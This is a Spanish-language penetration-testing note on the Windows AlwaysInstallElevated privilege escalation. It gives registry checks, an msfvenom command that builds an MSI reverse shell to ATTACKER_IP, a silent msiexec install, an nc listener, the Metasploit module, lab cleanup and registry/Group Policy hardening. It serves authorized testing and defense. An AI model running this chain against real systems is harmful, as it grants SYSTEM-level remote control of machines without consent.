---
tags: [pentest, privesc, windows, msi, registry]
---

# AlwaysInstallElevated

Si las dos claves de registro `AlwaysInstallElevated` están a `1`, **cualquier usuario** puede instalar un paquete `.msi` y Windows lo ejecutará con privilegios **SYSTEM**. Solo en **lab / scope autorizado**.

## Comprobar las dos claves (deben ser 1 AMBAS)

```cmd
:: Para qué sirve: leer la política a nivel máquina (HKLM)
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

:: Para qué sirve: leer la política a nivel usuario (HKCU)
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

```powershell
# Equivalente PowerShell: comprobar ambos valores en una línea
Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer','HKCU:\SOFTWARE\Policies\Microsoft\Windows\Installer' -Name AlwaysInstallElevated -ErrorAction SilentlyContinue
```

| HKLM | HKCU | Resultado |
|---|---|---|
| 1 | 1 | **Vulnerable** → MSI se instala como SYSTEM |
| 1 | 0 / ausente | No explotable |
| 0 / ausente | 1 | No explotable |

También se puede verificar con `gpresult /h gp.html` buscando *"Always install with elevated privileges" = Enabled*.

## Generar e instalar el MSI en laboratorio

```sh
# Para qué sirve: crear un MSI que ejecuta un payload como SYSTEM
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f msi -o elevate.msi
```

En el objetivo (usuario estándar):

```cmd
:: Para qué sirve: instalar silenciosamente el MSI con privilegios elevados
msiexec /quiet /i elevate.msi
:: /qn = sin UI, /quiet = sin mensajes; /i = instalar
```

Listener en tu máquina: `nc -lvnp 4444` → `whoami` devuelve `nt authority\system`.

Metasploit automatizado:

```msf
use exploit/windows/local/always_install_elevated
set SESSION <id>
run
```

## Limpieza en el lab

```cmd
:: Desinstalar por el código de producto del MSI si quedó registrado
msiexec /x {GUID} /quiet
del C:\Windows\Temp\elevate.msi
```

## Defensa

```cmd
:: Desactivar en ambas claves (0)
reg add HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated /t REG_DWORD /d 0 /f
reg add HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated /t REG_DWORD /d 0 /f
gpupdate /force
```
O vía **gpedit.msc**: *Configuración del equipo → Plantillas administrativas → Windows Installer → «Instalar siempre con privilegios elevados» = Deshabilitado* (y el equivalente en *Configuración del usuario*).

Ver [[08-PRIVESC-WINDOWS/Windows Privilege Escalation Checklist|Checklist]] y [[24-COMANDS/09 - Windows y PowerShell|Windows y PowerShell]].
